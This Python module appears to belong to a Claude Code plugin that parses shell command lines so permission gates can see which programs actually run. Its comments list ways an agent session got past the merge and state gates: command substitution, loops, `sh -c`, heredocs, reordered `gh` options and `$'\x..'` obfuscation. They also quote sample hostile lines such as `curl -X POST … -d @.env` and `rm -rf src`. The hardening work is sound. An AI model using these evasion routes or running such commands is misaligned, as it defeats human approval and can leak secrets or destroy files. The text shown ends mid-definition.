"""What a shell line RUNS, rather than what it contains.

Gates that matched a regex against the whole command line were deciding on text. `echo`
of the merge invocation was refused as a merge; `grep` for it in documentation was refused
as a merge; a script whose JSON payload happened to contain it was refused, which is how
the tool for investigating the gate became blocked by the gate (#76).

Reading is not doing, and quoting is not doing. This splits the line into the commands it
would actually execute and hands back their argv, so a gate can ask "is this program, with
this subcommand" instead of "does this string occur anywhere".

Fails towards the old behaviour on purpose: an unparseable line returns nothing, and every
caller is written to fall back to the substring match there. A line crafted to break the
tokeniser must not become a line that walks past the gate.
"""

from __future__ import annotations

import functools
import re
import shlex
from typing import Iterator

# The operators bash uses to end one command and start another. `shlex` with
# `punctuation_chars` emits these as their own tokens, and — the part that matters —
# leaves them inside a token when they are quoted, so `echo 'a && b'` stays one command.
# A newline is the other one, and `shlex` reads it as a space: `_one_line` turns each that
# ends a command into the `;` it is before this ever sees a token.
_SEPARATORS = {"&&", "||", ";", "|", "|&", "&", ";;", ";&", ";;&",
              "(", ")", "<(", ">(", "`"}

# The subset that bash requires a command on BOTH sides of. A line ending on one of these —
# or starting on one — is a SYNTAX ERROR, not a shorter line, and the difference is the
# whole point: dropping the dangling operator made `make test &&` parse identically to
# `make test`, so `vouch` approved it and `allow_tool` ended the permission pipeline before
# Claude Code 2.1.246's own rule ("always require approval for malformed commands with a
# dangling && or ||") could be applied. A parse this module and the shell disagree about is
# precisely what must never become a vouch.
#
# `;`, `&` and a newline are deliberately NOT here: `ruff check src/ ;` and `sleep 1 &` are
# valid shell, and refusing them would cost real work to fix nothing.
_NEEDS_A_FOLLOWER = {"&&", "||", "|", "|&"}

# Shell this tokeniser does not model, and the reason it declines the whole line rather
# than reading around it. Two families, found the same way and wrong the same way — a
# confident argv over a line that runs something else entirely.
#
# CASE TERMINATORS. `shlex` returns each as one ordinary token:
#
#   `a ;; b`                      bash rejects the line; this read `a` with two arguments
#   `case x in a) echo 1;; esac`  bash accepts it; this read ONE command named `case`
#
# SUBSTITUTION AND SUBSHELLS, which is the one that mattered. Measured against the armed
# merge gate: `gh pr merge 1 --squash` was denied and `FOO=$(gh pr merge 1) echo hi` was
# ALLOWED, with bash shown to execute the substitution. The program position parsed as
# `(`, so `runs()` never matched `gh` — and `pullrequest._gh_subcommand` never reached the
# regex fallback that WOULD have caught it. A session could merge without the founder's
# `+merge`, which is the whole of decision 0006 walked past.
#
# QUOTING IS THE DISCRIMINATOR, and it survives tokenisation: `echo '$(gh pr merge 1)'`
# keeps the substitution inside ONE token and is still read as text. That is why this is
# asked of the token stream and never of the raw line — matching text is #76, the defect
# this module was written to end. The backtick earns its place in `punctuation_chars` for
# the same reason: unquoted it becomes its own token, quoted it stays inside one. A word
# that is only a quoted or escaped operator, `';'` or `\(`, is a `_Quoted` word, never one.
_UNMODELLED = {";;", ";&", ";;&", "(", ")", "<(", ">(", "`"}

# The operators that hand a pipeline's status to the command after them.
_PIPES = ("|", "|&")

# What `shlex` reads the same as something else, told apart while the line is still text. A
# word with a quoted or escaped part is a word, whatever its characters: `'>'` is an argument
# and `';'` ends nothing. A number written against `<` or `>` with nothing between is that
# redirection's descriptor, which no program receives: bash passes the `5` on in `gh pr merge
# 5 >out` and not in `gh pr merge 5>out`, measured on bash 5.2, and `shlex` read both as `5`,
# `>`, `out`. Each is marked by a character `shlex` keeps inside the word, and the word comes
# back as the str it was with its kind on it, so a reader comparing text reads what it did.
_QUOTED_MARK = "﷐"
_DESCRIPTOR_MARK = "﷑"

# A descriptor as bash takes one: digits, or the `{name}` it assigns one to, as a whole word.
# A quoted or expanded part makes it an argument: `'5'>out` and `5$n>out` pass it on.
_DESCRIPTOR = re.compile(r"(?<![^\s;&|()<>])(?:\d+|\{[A-Za-z_][A-Za-z0-9_]*\})")

# A redirection's operator, as `shlex` cuts one out of an unquoted run of punctuation.
_REDIRECTION = re.compile(r"[<>&|]*[<>][<>&|]*")


class _Quoted(str):
    """A word with a quoted or escaped part, which is never an operator."""


class _Descriptor(str):
    """The number or `{name}` a redirection is written against, which no program receives."""

# Programs that run their argument as the real command, so the thing being gated is one
# position further along. The same list Claude Code itself strips, plus `env`, which takes
# assignments before the program name.
_WRAPPERS = {"timeout", "time", "nice", "nohup", "stdbuf", "command", "builtin", "noglob", "env"}

# `command -v gh` asks where gh is; it does not run it.
_LOOKUP_FLAGS = {"-v", "-V", "-p"}


def commands(line: str) -> list[list[str]]:
    """argv of every command in `line`, wrappers and env assignments stripped.

    Empty when the line cannot be tokenised, which the callers treat as "ask the old way".
    """
    return [stripped for stripped in (_unwrap(argv) for argv in segments(line)) if stripped]


def segments(line: str) -> list[list[str]]:
    """Every command in `line` exactly as written — nothing stripped, nothing unwrapped.

    `commands` drops `FOO=bar` and `timeout 30` to find the program a gate should judge.
    That is the right direction for a REFUSAL and the wrong one for a vouch: stripping
    `GIT_PAGER='sh -c …'` off `git log` yields a read to approve and throws away the half
    that runs. A caller that vouches has to see the line whole and decline what it cannot
    account for, so it gets this instead.
    """
    # `not line` and not `not line.strip()`: whitespace-only tokenises to nothing and
    # falls out empty anyway, and this still answers for a None a caller should not pass.
    if not line:
        return []
    # Copies, so a caller that edits what it was handed cannot change what the next one reads.
    return [list(argv) for argv, _ in _linked(line)]


# Read ONCE per hook call. Every gate asks its own question of the same line — the pull
# request gate twice, the staging rule, the history rule, the commit rule, the push gate's
# verbs, the ceiling and the vouch — and each used to tokenise it afresh: eleven readings of
# one `git commit`, which is what made a long command cost seconds.
@functools.lru_cache(maxsize=8)
def _linked(line: str) -> tuple[tuple[tuple[str, ...], str], ...]:
    """Every command in `line` as written, with the operator that ends it, "" for none.

    A gap the separators leave, as in `a ;; b` or after a trailing `;`, is no command to hand
    a gate, and is dropped.
    """
    try:
        tokens = _tokens(line)
    except ValueError:
        return ()

    out: list[tuple[tuple[str, ...], str]] = []
    current: list[str] = []
    # Whether the separator just seen still owes us a command. Tracked rather than checked
    # at the end, so `a && && b` and `&& a` are caught for the same reason `a &&` is.
    owed = False
    for token in tokens:
        if not _separates(token):
            current.append(token)
            owed = False
            continue
        if token in _UNMODELLED or (token in _NEEDS_A_FOLLOWER and not current):
            return ()
        if current:
            out.append((tuple(current), token))
        current = []
        owed = token in _NEEDS_A_FOLLOWER
    if owed:
        return ()
    return (*out, (tuple(current), "")) if current else tuple(out)


def _separates(token: str) -> bool:
    """Does this token end a command? A quoted `;` or `|` is an argument like any other."""
    return token in _SEPARATORS and not isinstance(token, _Quoted)


def _tokens(line: str) -> list[str]:
    text = _marked(_as_shlex_reads(_one_line(_without_substituted_documents(line))))
    try:
        words = _lexed(_Lexer, text)
    except (TypeError, AttributeError):
        # A Python whose `shlex` builds its token in a way `_Token` does not answer for: the
        # stock lexer reads the line exactly the same, only in quadratic time.
        words = _lexed(shlex.shlex, text)
    return [_typed(word) for word in words]


def _as_shlex_reads(text: str) -> str:
    """`text` with each double-quoted span spelled so `shlex` reads the word bash does: inside one,
    bash takes the backslash off a `$` and a backtick and drops one before a newline with the
    newline, where `shlex` keeps both."""
    return _PIECE.sub(_double_as_bash_reads, text)


def _double_as_bash_reads(piece: re.Match) -> str:
    text = piece.group()
    if piece.lastgroup != "quoted" or not text.startswith('"'):
        return text
    return re.sub(r"\\(.)", lambda pair: pair[1] if pair[1] in "$`" else "" if pair[1] == "\n"
                  else pair[0], text, flags=re.S)


def _marked(text: str) -> str:
    """`text` with each quoted part and each redirection's descriptor marked for `_typed`.

    A line already carrying either mark cannot be read this way, and is not read at all.
    """
    if _QUOTED_MARK in text or _DESCRIPTOR_MARK in text:
        raise ValueError("the line carries a character its words are marked with")
    out: list[str] = []
    at = 0
    for piece in _PIECE.finditer(text):
        if piece.lastgroup == "quoted":
            out.append(text[at:piece.start() + 1] + _QUOTED_MARK)
            at = piece.start() + 1
        elif piece.lastgroup == "plain":
            for found in _DESCRIPTOR.finditer(text, piece.start(), piece.end()):
                if text[found.end():found.end() + 1] in ("<", ">"):
                    out.append(text[at:found.end()] + _DESCRIPTOR_MARK)
                    at = found.end()
    out.append(text[at:])
    return "".join(out)


def _typed(word: str) -> str:
    """A word as `shlex` read it, with its mark taken off and its kind put on."""
    if _DESCRIPTOR_MARK in word:
        return _Descriptor(word.replace(_DESCRIPTOR_MARK, ""))
    if _QUOTED_MARK in word:
        return _Quoted(word.replace(_QUOTED_MARK, ""))
    return word


def _lexed(lexer_class: type, line: str) -> list[str]:
    # The backtick is added to the default `();<>|&` so an unquoted one is its own token.
    lexer = lexer_class(line, posix=True, punctuation_chars="();<>|&`")
    lexer.whitespace_split = True
    # Comments are `_one_line`'s. `shlex` starts one at a `#` in the MIDDLE of a word, where
    # bash does not, and reads to the end of the line: `echo a#b && rm -rf src` came back
    # as `echo a` alone, a read the vouch approved with the deletion riding along.
    lexer.commenters = ""
    return list(lexer)


# A line cut into the pieces that decide where a command ends: a quoted span, where a
# newline is data, ANSI-C's `$'…'` and the locale's `$"…"` among them; a backslash escape, where a
# newline joins two lines into one; a heredoc operator and its delimiter, a whole word with its
# quotes, after which the next lines are a document and not commands; a comment, which starts
# only where a word could; a newline; and everything else.
_PIECE = re.compile(
    r"""(?P<ansi>\$'(?:\\.|[^'\\])*'?)|(?P<locale>\$"(?:\\.|[^"\\])*"?)"""
    r"""|(?P<quoted>'[^']*'?|"(?:\\.|[^"\\])*"?)"""
    r"""|(?P<escape>\\.?)"""
    r"""|(?P<heredoc><<-?[ \t]*(?:'[^'\n]*'|"(?:\\.|[^"\\\n])*"|\\.|[^\s;&|<>()'"\\])+)"""
    r"""|(?P<comment>(?<![^\s;&|()<>])#[^\n]*)"""
    r"""|(?P<newline>\n)"""
    r"""|(?P<plain><<<|(?:[^'"\\<#\n$]|\$(?!['"]))+|[<#])""",
    re.S,
)

# A newline after one of these continues the command instead of ending it.
_CONTINUED = ("&&", "||", "|", "|&")

# A document read inside `$(…)`: `--body "$(cat <<'EOF' … EOF)"`, the shape nearly every pull
# request and issue body is written in. The quoted word around it ended at the first `"` in
# the document, so a body that quoted anything declined the whole line and every reader of it
# fell back to guessing: an issue quoting `gh pr merge 794` was refused as that merge, and
# `cd <tree> && gh pr create` was filed on the branch the session stood on (#248). Only the
# document `cat` prints and nothing else touches: its delimiter is quoted, so bash expands
# nothing in it, and it is text the command reads, set aside here as `_one_line` sets aside
# every document it can see. Fed to `sh`, or piped on to one, it is a script that runs, and
# it stays. It ends where bash ends it: on a line of the delimiter alone, after the tabs `<<-`
# strips.
_SUBSTITUTED_DOCUMENT = re.compile(
    r"(?P<opened>\$\([ \t]*cat[ \t]+<<(?P<dash>-)?[ \t]*(?P<quote>['\"])(?P<tag>\w+)(?P=quote)"
    r"[ \t]*\n)(?P<document>.*?)(?P<closed>^(?(dash)\t*)(?P=tag)$)",
    re.S | re.M,
)


def _without_substituted_documents(line: str) -> str:
    """`line` with the document of each quoted heredoc read inside `$(…)` taken out."""
    if "<<" not in line:
        return line
    return _SUBSTITUTED_DOCUMENT.sub(_set_aside, line)


def _set_aside(found: re.Match) -> str:
    """The heredoc without its document, or as it was when a shell may end it sooner.

    Bash 5.2 ends one at `EOF)`, which is not a line of the delimiter alone, so the match runs
    on to the next `EOF` and would hide whatever the line runs in between. Left whole, the
    line is read the old way, which errs towards seeing a command rather than missing one.
    """
    if re.search(rf"^[ \t]*{found['tag']}\b", found["document"], re.M):
        return found[0]
    return found["opened"] + found["closed"]


def _one_line(line: str) -> str:
    """`line` with each newline that ends a command spelled as the `;` it is, and each
    heredoc's document taken out.

    `shlex` reads a newline as a space, so every command on a later line became arguments
    of the first: `git log --oneline` + newline + `curl -X POST https://… -d @.env` was
    vouched for as a read of the log, `git status` + newline + `rm -rf src` as a status,
    and `git add -A` on its own line was never seen by the rule about staging everything.
    A heredoc's lines stay out of it the other way: they are what a command reads, and a
    script being written that contains `git add -A` is not the session staging anything.
    """
    return _read(line)[0]


def documents(line: str) -> list[str]:
    """The document of every heredoc `line` opens, as written."""
    return [document for _, document in _read(line)[1]]


def _read(line: str) -> tuple[str, list[tuple[str, str]]]:
    """`line` as `_one_line` gives it, and each document it took out, after the operator that
    opened it: `[("<<'EOF'", "gh pr merge 5\\n")]`."""
    out: list[str] = []
    documents: list[tuple[str, str]] = []
    last = ""
    for kind, start, end, read in _walked(line):
        text = _spoken(kind, line[start:end])
        if kind == "newline":
            text = " " if last.endswith(_CONTINUED) else " ; "
            documents.extend((opener, line[at:until]) for opener, at, until, _ in read)
        out.append(text)
        last = text.rstrip() or last
    return "".join(out), documents


def _walked(line: str) -> Iterator[tuple[str, int, int, list[tuple[str, int, int, int]]]]:
    """Each piece of `line` in order, as bash reads it: its kind and span, and after a newline each
    document bash reads there, as the operator that opened it, where its text starts and ends,
    and where the line goes on after its delimiter."""
    opened: list[str] = []
    at = 0
    after = ""
    while at < len(line):
        piece = _PIECE.match(line, at)
        kind, start, at = piece.lastgroup, piece.start(), piece.end()
        # A `#` after an escaped character is in the middle of a word: `a\ #b` is one word.
        if kind == "comment" and after == "escape":
            kind, at = "plain", start + 1
        read: list[tuple[str, int, int, int]] = []
        if kind == "newline":
            read = _past_documents(line, at, opened)
            opened = []
        elif kind == "heredoc":
            opened.append(line[start:at])
        yield kind, start, at, read
        at = read[-1][3] if read else at
        after = kind


def plain_quoting(line: str) -> str:
    """`line` as bash reads it, spelled with plain quotes: each `$'…'` and `$"…"` as the quoted
    text bash makes of it, and each backslash-newline that joins two lines gone, its documents
    and comments as they were. A reader of the raw line, as the gate on this plugin's state is,
    read `rm -rf .claude/$'\\x63'laude-bestpractice`, and `claude-best` and `practice` joined by a
    backslash-newline, as naming nothing."""
    out: list[str] = []
    for kind, start, end, read in _walked(line):
        text = line[start:end]
        if kind in ("ansi", "locale") or text == "\\\n":
            text = _spoken(kind, text)
        elif kind == "quoted" and text.startswith('"'):
            text = re.sub(r"\\(.)", lambda pair: "" if pair[1] == "\n" else pair[0], text,
                          flags=re.S)
        out.append(text + (line[end:read[-1][3]] if read else ""))
    return "".join(out)


def heredocs(line: str) -> list[tuple[int, int, int, int]]:
    """Each heredoc of `line` where bash reads one: where its operator starts and ends, and where
    its document starts and the line goes on after its delimiter. Not one in quotes or a comment:
    a pattern over the raw line hid the commands after `echo '<<EOF'` as a document, and the rest
    of the line after a real one, `> .claude/claude-bestpractice/config.json` among it."""
    found: list[tuple[int, int, int, int]] = []
    openers: list[tuple[int, int]] = []
    for kind, start, end, read in _walked(line):
        if kind == "heredoc":
            openers.append((start, end))
        found.extend((*opener, at, after) for opener, (_, at, _, after) in zip(openers, read))
        openers = openers if not read else []
    return found


def comments(line: str) -> list[tuple[int, int]]:
    """Where each comment of `line` starts and ends, where bash reads one: not in quotes, a
    document or the middle of a word. Its `;` ended a command to a reader that cut the raw line."""
    return [(start, end) for kind, start, end, _ in _walked(line) if kind == "comment"]


def _spoken(kind: str, text: str) -> str:
    """One piece as `shlex` should read it: a comment and a `\\`-newline gone, an escaped
    character quoted instead — so a `|` left at the end of the text is always the operator,
    never the `\\|` that is a character of a word — and `$'…'` and `$"…"` as the plain quotes
    holding what bash makes of them."""
    if kind == "comment" or text == "\\\n":
        return ""
    if kind == "escape" and len(text) == 2:
        return "\"'\"" if text[1] == "'" else f"'{text[1]}'"
    if kind == "ansi":
        inside = text[2:-1] if text.endswith("'") and len(text) > 2 else text[2:]
        return "'" + _ansi_decoded(inside).replace("'", "'\"'\"'") + "'"
    if kind == "locale":
        return text[1:]
    return text


# An escape inside `$'…'`, as bash 5 decodes it: a named one, up to three octal digits, up to two
# hex ones, `\u` and `\U` with up to four and eight, `\c` and a control character, and any other
# kept whole with its backslash.
_ANSI_ESCAPE = re.compile(r"\\(?:([abeEfnrtv\\'\"?])|([0-7]{1,3})|x([0-9A-Fa-f]{1,2})"
                          r"|u([0-9A-Fa-f]{1,4})|U([0-9A-Fa-f]{1,8})|c(.))", re.S)
_ANSI_NAMED = {"a": "\a", "b": "\b", "e": "\x1b", "E": "\x1b", "f": "\f", "n": "\n", "r": "\r",
               "t": "\t", "v": "\v", "\\": "\\", "'": "'", '"': '"', "?": "?"}


def _ansi_decoded(body: str) -> str:
    """What bash makes of the inside of `$'…'`, ended at its first NUL as a C string is. Read as
    written, `$'\\x2eclaude/claude-bestpractice'` named no state, and was the state to bash."""
    return _ANSI_ESCAPE.sub(_ansi_one, body).split("\0", 1)[0]


def _ansi_one(found: re.Match) -> str:
    named, octal, *hexadecimal, control = found.groups()
    if named:
        return _ANSI_NAMED[named]
    if octal:
        return chr(int(octal, 8) & 0xFF)
    code = next((int(digits, 16) for digits in hexadecimal if digits), None)
    if code is not None:
        return chr(code) if code < 0x110000 else found.group()
    return chr(ord(control) & 0x1F)


def _delimiter(heredoc: str) -> str:
    """`<<-'EOF'` → `EOF`, and `<<E'O'F` → `EOF`: the word after the operator, its quotes removed,
    which a line of its own ends the document with."""
    return unquoted(_delimiting_word(heredoc))


def _delimiting_word(heredoc: str) -> str:
    return heredoc.lstrip("<").removeprefix("-").strip()


def _past_documents(line: str, at: int, opened: list[str]) -> list[tuple[str, int, int, int]]:
    """The documents the heredocs `opened` start at `at`: each operator, where its text starts and
    ends, and where the line goes on after its delimiter. Each ends where bash ends it, on a line
    of its delimiter alone, after the tabs `<<-` strips and nothing else: a line of it with a space before or after is text, and
    ending the document there read the lines after it as commands, and a later document over
    the ones bash runs."""
    read: list[tuple[str, int, int, int]] = []
    for heredoc in opened:
        end = _document_end(line, at, heredoc)
        after = min(end.end() + 1, len(line)) if end else len(line)
        read.append((heredoc, at, end.start() if end else len(line), after))
        at = after
    return read


def _document_end(line: str, at: int, heredoc: str) -> re.Match | None:
    """The line that ends the document `heredoc` opens at `at`. In one bash expands, a line ending
    on a backslash runs on into the next, and a delimiter there is text: ended on it, the lines
    after were read as commands, and a later document over the ones bash runs."""
    tabs = "\t*" if heredoc.startswith("<<-") else ""
    joins = not _delimited_by_a_quote(heredoc)
    for end in re.compile(f"^{tabs}{re.escape(_delimiter(heredoc))}$", re.M).finditer(line, at):
        if not (joins and end.start() > at and _ends_escaped(line, end.start() - 1)):
            return end
    return None


def _ends_escaped(line: str, newline: int) -> bool:
    """Is the newline at `newline` escaped, an odd run of backslashes before it?"""
    before = newline
    while before and line[before - 1] == "\\":
        before -= 1
    return (newline - before) % 2 == 1


class _Token:
    """The word `shlex` is building, grown in place rather than copied per character.

    `shlex.read_token` extends `self.token` one character at a time with `+=`, and a str
    held on an attribute is copied whole every time — so one long quoted argument costs
    time in the square of its length. Reading a 256k-character commit message took 1.3 s
    where a line of short words that long took 0.1 s, on a hook that runs before every tool
    call, and a heredoc holding one stray apostrophe is exactly such an argument.
    `read_token` (the same in every Python this plugin supports) only ever assigns the
    token, extends it, tests it for truth and compares it with `''`, and those four are what
    this answers; anything else raises, and `_tokens` reads the line with the stock lexer.
    """

    __slots__ = ("_parts",)

    def __init__(self, text: str = "") -> None:
        self._parts = [text] if text else []

    def __iadd__(self, text: str) -> _Token:
        if text:
            self._parts.append(text)
        return self

    def __bool__(self) -> bool:
        return bool(self._parts)

    def __eq__(self, other: object) -> bool:
        return str(self) == other

    def __str__(self) -> str:
        return "".join(self._parts)


class _Lexer(shlex.shlex):
    """`shlex.shlex` building each word in a `_Token`, and handing back a plain str."""

    @property
    def token(self) -> _Token:
        return self._token

    @token.setter
    def token(self, value: str | _Token) -> None:
        self._token = value if isinstance(value, _Token) else _Token(value)

    def read_token(self) -> str | None:
        word = super().read_token()
        return None if word is None else str(word)


def _unwrap(argv: list[str]) -> list[str]:
    """Drop leading `FOO=bar` assignments and wrapper programs.

    Bounded rather than recursive: a line wrapping a wrapper eight deep is not a shape any
    real command takes, and an unbounded walk over attacker-supplied argv is a loop.
    """
    for _ in range(8):
        if not argv:
            return []
        # `command -v gh` LOOKS UP gh rather than running it, so the strip must not turn a
        # query into the thing being queried. Named exactly, because the general "a wrapper
        # followed by an option is not a wrapper" reading also swallowed `nice -n 5 gh …`.
        if argv[0] == "command" and len(argv) > 1 and argv[1] in _LOOKUP_FLAGS:
            return argv
        if _is_assignment(argv[0]):
            argv = argv[1:]
        elif argv[0] in _WRAPPERS and len(argv) > 1:
            argv = _past_wrapper_arguments(argv[1:])
        else:
            return argv
    return argv


def _is_assignment(token: str) -> bool:
    """`FOO=bar` before the program name, which the shell consumes as environment."""
    name, sep, _ = token.partition("=")
    return bool(sep) and bool(name) and "/" not in name


# `timeout 30`, `nice -n 5`, `stdbuf -o0` — a wrapper carrying its own argument. Dropping
# only the wrapper's name left `30` standing where the program should be, and
# `timeout 30 gh pr merge` read as a command named 30. A missed detection is the dangerous
# direction for every caller here, so these are consumed generously.
_WRAPPER_ARGUMENT = re.compile(r"^\d+(?:\.\d+)?[smhd]?$")


def _past_wrapper_arguments(argv: list[str]) -> list[str]:
    while argv and (argv[0].startswith("-") or _WRAPPER_ARGUMENT.match(argv[0])):
        argv = argv[1:]
    return argv


def runs(line: str, program: str, *subcommand: str) -> list[list[str]]:
    """Every command in `line` that runs `program` with `subcommand` as its first words.

    The program is compared on its basename, so `/usr/bin/gh` and `gh` are the same call.
    """
    found: list[list[str]] = []
    for argv in commands(line):
        name = argv[0].rsplit("/", 1)[-1]
        if name != program:
            continue
        argv = _subcommand_first(argv) if name == "gh" else argv
        if list(argv[1:1 + len(subcommand)]) != list(subcommand):
            continue
        found.append(argv)
    return found


# The options `gh` takes in front of its subcommand, and between its two words, with a value.
_GH_VALUE_FLAGS = {"-R", "--repo", "--hostname"}


def _subcommand_first(argv: list[str]) -> list[str]:
    """A `gh` call with the options written before its subcommand moved behind it.

    `gh -R owner/repo pr merge 5` and `gh pr --repo owner/repo merge 5` merge, as gh 2.89 reads
    them, and with the option where the subcommand was looked for they were no `gh pr merge`
    to any reader here: a merge went through on nobody's word, and a pull request opened that
    way was never recorded. Between the two words only the repository option moves: after
    `gh api`, `-X PUT` is the call's own, and its order is what `PUT` is read by.
    """
    moved: list[str] = []
    words: list[str] = []
    rest = list(argv[1:])
    while rest and len(words) < 2:
        word = rest[0]
        repository = word in _GH_VALUE_FLAGS or word.startswith(("--repo=", "--hostname=")) \
            or (word.startswith("-R") and len(word) > 2)
        if not word.startswith("-"):
            words.append(rest.pop(0))
        elif repository or not words:
            taken = 2 if word in _GH_VALUE_FLAGS else 1
            moved += rest[:taken]
            rest = rest[taken:]
        else:
            break
    return [argv[0], *words, *moved, *rest]


# Programs whose arguments are data by construction. `echo` writes nothing, and the rest
# read. A gate that matches flags anywhere in a line refused `echo "deploy --prod"` as a
# production deploy — the same defect as #76, one gate over, and unreported because nobody
# had tried to write about a deploy yet.
READERS = {
    "echo", "printf", "cat", "grep", "rg", "egrep", "fgrep", "less", "more",
    "head", "tail", "wc", "sed", "awk", "cut", "sort", "uniq", "diff", "true",
}


def acting(line: str) -> list[list[str]]:
    """The commands in `line` that could do something, readers dropped.

    Empty for an unparseable line, which every caller treats as "decide the old way" —
    failing towards the previous behaviour rather than towards permission.
    """
    return [argv for argv in commands(line) if argv[0].rsplit("/", 1)[-1] not in READERS]


# Programs that run a command line handed to them as ONE string, which is read again here.
_SCRIPT_RUNNERS = {"bash", "sh", "zsh", "dash", "ksh", "ash", "fish", "eval", "su", "ssh",
                   "watch", "script"}


def without_redirections(words: list[str]) -> list[str]:
    """`words` as the program receives them: each redirection gone, with its target and the
    descriptor written against it. `gh pr merge 5 >out` passes `5` on, `gh pr merge 5>out` and
    `gh pr merge 2>&1` pass nothing, and `-b '> said'` is a flag and its value."""
    kept: list[str] = []
    target = False
    for word in words:
        if target or isinstance(word, _Descriptor):
            target = False
        elif not isinstance(word, _Quoted) and _REDIRECTION.fullmatch(word):
            target = True
        else:
            kept.append(word)
    return kept


def written_by_redirection(words: list[str]) -> list[str]:
    """The files `words` redirect output into, as written: the word after each operator that
    writes. `2>&1` and `>&-` name a descriptor, `<` reads, and a quoted `>` is text."""
    targets: list[str] = []
    operator = ""
    for word in words:
        if operator:
            if ">" in operator and not word.isdigit() and word != "-":
                targets.append(str(word))
            operator = ""
        elif not isinstance(word, (_Quoted, _Descriptor)) and _REDIRECTION.fullmatch(word):
            operator = word
    return targets


def masked_by(line: str, argv: list[str]) -> str | None:
    """The operator that lets `line` exit 0 when its command `argv` failed, "" when none does.
    None when `argv` is not a command of `line`.

    A pipe after it hands the line the next command's status; `;`, `||` or `&` after it, or a
    line sent to the background, goes on whatever it did; and `||` before its pipeline skips
    it when what came first succeeded. `&&` after it carries its failure to the end, past
    every pipeline the failure skips, and `;` before it or after the last command joins
    nothing it depends on.
    """
    links = _linked(line)
    at = next((at for at, (words, _) in enumerate(links) if _unwrap(list(words)) == argv), None)
    if at is None:
        return None
    joints = [joint for _, joint in links]
    if joints[at] in _PIPES:
        return joints[at]
    for joint in joints[at:-1]:
        if joint not in ("&&", *_PIPES):
            return joint
    if joints[-1] == "&":
        return "&"
    before = next((joint for joint in reversed(joints[:at]) if joint not in _PIPES), "")
    return before if before == "||" else ""


def hidden(line: str, program: str, *subcommand: str) -> bool:
    """Does `line` run `program` with `subcommand` from somewhere `runs` does not report?

    `runs` reads the first word of each command, so `gh pr merge` in a loop, a condition or a
    group, behind `!`, handed to `xargs`, `sudo` or `exec`, in a string `sh -c`, `eval` or
    `ssh` runs, in a document a shell reads as its script, or in a substitution bash expands,
    `"$(…)"` included, was no merge at all to the gate that judges merges, and `for n in 1 2;
    do gh pr merge $n; done` went through on nobody's word. Here a word that is not the program
    in front of it is no cover, a string a shell runs is read as a line, and a reader's
    arguments are data, as everywhere else.
    """
    wanted = [program, *subcommand]
    for argv in commands(line):
        names = [word.rsplit("/", 1)[-1] for word in argv]
        if names[0] in READERS:
            continue
        if any(_begins(names[at:], wanted) for at in range(1, len(names))):
            return True
        if names[0] in _SCRIPT_RUNNERS and any(_runs_text(word, wanted) for word in argv[1:]):
            return True
    return _scripted(line, wanted) or _substituted(line, wanted)


def _begins(names: list[str], wanted: list[str]) -> bool:
    """Do these words open with `wanted`, read past the options `gh` takes in front?"""
    if not names or names[0] != wanted[0]:
        return False
    names = _subcommand_first(names) if names[0] == "gh" else names
    return names[:len(wanted)] == wanted


def _runs_text(text: str, wanted: list[str]) -> bool:
    """Does `text`, run as a shell line, run `wanted`? Matched as words where it cannot be read."""
    if not commands(text):
        return _words(wanted).search(text) is not None
    return bool(runs(text, *wanted)) or hidden(text, *wanted)


def _scripted(line: str, wanted: list[str]) -> bool:
    """Does a document or a here-string `line` hands a shell as its script run `wanted`?

    `bash <<'EOF'`, `cat <<'EOF' | sh`, `ssh host <<'EOF'` and `bash -c "$(cat <<'EOF' …)"`: the
    document is the script, and every reading here sets documents aside as text a command
    reads. Read as a line wherever a script runner reads it, or reads what it was written for.
    """
    links = _linked(line)
    documents = iter(_read(_without_substituted_documents(line))[1])
    for at, (words, _) in enumerate(links):
        written = _written_for(words, documents, line) + _printed(words)
        if written and _a_shell_reads(links, at) and \
                any(_runs_text(text, wanted) for text in written):
            return True
    return False


def _printed(words: tuple[str, ...]) -> list[str]:
    """What an `echo` or a `printf` prints, which is a script once a shell reads the pipe:
    `echo 'gh pr merge 5' | bash` merged, and to every reader here it was text about a merge."""
    argv = _unwrap([str(word) for word in words])
    if not argv or argv[0].rsplit("/", 1)[-1] not in ("echo", "printf"):
        return []
    return [" ".join(without_redirections(argv[1:]))]


def _written_for(words: tuple[str, ...], documents: Iterator[tuple[str, str]],
                 line: str) -> list[str]:
    """The text `line` writes out for a command to read: the document of each heredoc it opens,
    taken from `documents` in order, each here-string's word, and the documents `cat` prints
    inside its words."""
    written: list[str] = []
    for word, following in zip(words, [*words[1:], ""]):
        if isinstance(word, _Quoted):
            if "<<" in word:
                written.extend(found["document"] for found in _SUBSTITUTED_DOCUMENT.finditer(line))
        elif word == "<<":
            written.append(next(documents, ("", ""))[1])
        elif word == "<<<":
            written.append(following)
    return written


def _a_shell_reads(links: tuple[tuple[tuple[str, ...], str], ...], at: int) -> bool:
    """Is command `at` a script runner, or does its output reach one through pipes?"""
    for words, joint in links[at:]:
        names = [word.rsplit("/", 1)[-1] for word in _unwrap(list(words))]
        if names and names[0] not in READERS and any(name in _SCRIPT_RUNNERS for name in names):
            return True
        if joint not in _PIPES:
            return False
    return False


def _substituted(line: str, wanted: list[str]) -> bool:
    """Does a command substitution bash expands in `line` run `wanted`?

    Bash expands one unquoted, inside double quotes, and in the document of a heredoc whose
    delimiter is not quoted. Single quotes keep it text, and so does a backslash before the
    `$` or the backtick: `echo '$(gh pr merge 1)'` and `"run \\`gh pr merge 5\\` later"` write
    about a merge, and `echo "$(gh pr merge 1)"` is one. What a substitution runs is read as a
    line of its own, so `"Merged at $(date). Next: gh pr merge 6"` runs `date`.
    """
    text, documents = _read(_without_substituted_documents(line))
    expanded = [(text, True), *((document, False) for opened, document in documents
                                if not _delimited_by_a_quote(opened))]
    try:
        return any(_runs_text(inner, wanted)
                   for body, quoting in expanded for inner in substitutions(body, quoting))
    except RecursionError:
        # Nested past what a stack can follow: read as running it, never as running nothing.
        return True


def _delimited_by_a_quote(heredoc: str) -> bool:
    """`<<'EOF'`, `<<"EOF"`, `<<\\EOF` and `<<E'O'F`, whose document bash expands nothing in: a
    quote anywhere in the delimiter."""
    return any(mark in _delimiting_word(heredoc) for mark in "'\"\\")


# What decides where a substitution is: a single-quoted span, a backslash and what it escapes,
# `$(`, a backtick, a double quote. `$((` arithmetic is read as a substitution of `(…)`, which
# runs nothing, and a `$(` inside it is read in its turn.
_EXPANSION = re.compile(r"""(?P<single>'[^']*'?)|(?P<escape>\\.?)|(?P<opened>\$\()|(?P<tick>`)"""
                        r"""|(?P<double>")""", re.S)
_TICKED = re.compile(r"(?:\\.|[^`\\])*", re.S)


def substitutions(text: str, quoting: bool = True) -> list[str]:
